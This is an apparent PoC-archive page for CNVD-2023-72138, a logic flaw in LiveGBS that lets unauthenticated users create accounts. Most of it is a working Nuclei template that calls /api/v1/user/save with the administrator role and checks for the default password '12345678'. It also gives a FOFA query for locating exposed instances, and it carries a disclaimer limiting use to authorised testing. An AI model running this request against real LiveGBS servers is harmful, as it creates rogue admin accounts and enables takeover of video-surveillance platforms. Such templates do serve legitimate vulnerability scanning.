---
title: 'CNVD-2023-72138: LiveGBS user/save - Logical Flaw'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Live GBS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-72138.yaml
biupoc_url: https://poc.biu.life/ti/w9uVbgJocs8yz-da6lezQiRzrDc-eC5IIy96ys1tJMUfSlfwF8k8D-DYK_5fXHhzGV6SH4EysJj_qO7RAu5v1Pnjf26WF2VCSQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-72138.yaml
- https://s4e.io/tools/livegbs-account-takeover-cnvd-2023-72138
- https://github.com/adminlove520/pocWiki/blob/main/LiveGBS%E5%AD%98%E5%9C%A8%E9%80%BB%E8%BE%91%E7%BC%BA%E9%99%B7%E6%BC%8F%E6%B4%9E(CNVD-2023-72138).md
- https://avd.aliyun.com/detail?id=AVD-2023-1700076
- https://cn-sec.com/archives/tag/cnvd-2023-72138
- https://blog.csdn.net/nglj9527/article/details/139061127
- http://yun.loudong.org.cn/?thread-21.htm
- https://www.sxxdckj.com/cms/a/an-hui-qing-shi-xin-xi-ke-ji-you-xian-gong-si-LiveGBS-cun-zai-luo-ji-que-xian-lou-dong-CNVD-2023-72138.html
---

# CNVD-2023-72138: LiveGBS user/save - Logical Flaw

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w9uVbgJocs8yz-da6lezQiRzrDc-eC5IIy96ys1tJMUfSlfwF8k8D-DYK_5fXHhzGV6SH4EysJj_qO7RAu5v1Pnjf26WF2VCSQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Live GBS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a logic defect vulnerability in LiveGBS user/save. Unauthenticated attackers can exploit this vulnerability to arbitrarily add users, resulting in the takeover of background services and causing adverse effects such as information leakage.

## PoC

```yaml
id: CNVD-2023-72138

info:
  name: LiveGBS user/save - Logical Flaw
  author: pussycat0x
  severity: high
  description: |
    There is a logic defect vulnerability in LiveGBS user/save. Unauthenticated attackers can exploit this vulnerability to arbitrarily add users, resulting in the takeover of background services and causing adverse effects such as information leakage.
  reference:
    - https://github.com/wy876/POC/blob/main/LiveGBS%E5%AD%98%E5%9C%A8%E9%80%BB%E8%BE%91%E7%BC%BA%E9%99%B7%E6%BC%8F%E6%B4%9E(CNVD-2023-72138).md
  metadata:
    max-request: 1
    verified: true
    fofa-query: icon_hash="-206100324"
  tags: cnvd,cnvd2023,livegbs,info-leak,vuln

variables:
  user: "{{to_lower(rand_base(5))}}"

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/user/save?ID=&Username={{user}}&Role=管理员&Enable=true"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"DefaultUserPassword": "12345678"'
          - 'ID'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ea5b59ee083ebcb37b267b0768a79a84a844d4fd619d23e117ce06af38781a1d02201d695fdebd51af489401cde56651379f838cc87639fd21aa8c5d9922bf413229:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2023-72138-livegbs-user-save-logical-flaw.yaml`](../../pocs/2025/2025_cnvd-2023-72138-livegbs-user-save-logical-flaw.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-72138.yaml
- https://s4e.io/tools/livegbs-account-takeover-cnvd-2023-72138
- https://github.com/adminlove520/pocWiki/blob/main/LiveGBS%E5%AD%98%E5%9C%A8%E9%80%BB%E8%BE%91%E7%BC%BA%E9%99%B7%E6%BC%8F%E6%B4%9E(CNVD-2023-72138).md
- https://avd.aliyun.com/detail?id=AVD-2023-1700076
- https://cn-sec.com/archives/tag/cnvd-2023-72138
- https://blog.csdn.net/nglj9527/article/details/139061127
- http://yun.loudong.org.cn/?thread-21.htm
- https://www.sxxdckj.com/cms/a/an-hui-qing-shi-xin-xi-ke-ji-you-xian-gong-si-LiveGBS-cun-zai-luo-ji-que-xian-lou-dong-CNVD-2023-72138.html
